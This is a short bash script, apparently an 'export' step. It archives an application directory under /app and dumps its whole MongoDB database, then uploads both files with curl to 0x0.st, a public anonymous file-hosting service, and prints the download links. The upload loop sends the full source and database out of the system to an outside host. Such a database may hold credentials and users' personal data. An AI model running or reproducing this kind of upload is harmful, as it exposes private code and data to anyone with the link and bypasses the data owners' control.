#!/bin/bash
echo EXPORT_START
which mongodump mongotop mongo mongosh 2>/dev/null
ls /app
echo ---
tar czf /tmp/app_export.tar.gz --exclude='frontend/node_modules' --exclude='backend/venv' --exclude='backend/__pycache__' --exclude='.git' -C /app . 2>/dev/null && echo TAR_OK
ls -la /tmp/app_export.tar.gz 2>/dev/null
(mongodump --archive=/tmp/mongo.dump --gzip 2>/dev/null || mongodump --uri="mongodb://127.0.0.1:27017" --archive=/tmp/mongo.dump --gzip 2>/dev/null) && echo DUMP_OK || echo DUMP_FAIL
ls -la /tmp/mongo.dump 2>/dev/null
for f in /tmp/app_export.tar.gz /tmp/mongo.dump; do
  if [ -f "$f" ]; then
    url=$(curl -s -F "file=@$f" https://0x0.st)
    echo "UPLOADED $f -> $url"
  fi
done
echo EXPORT_DONE
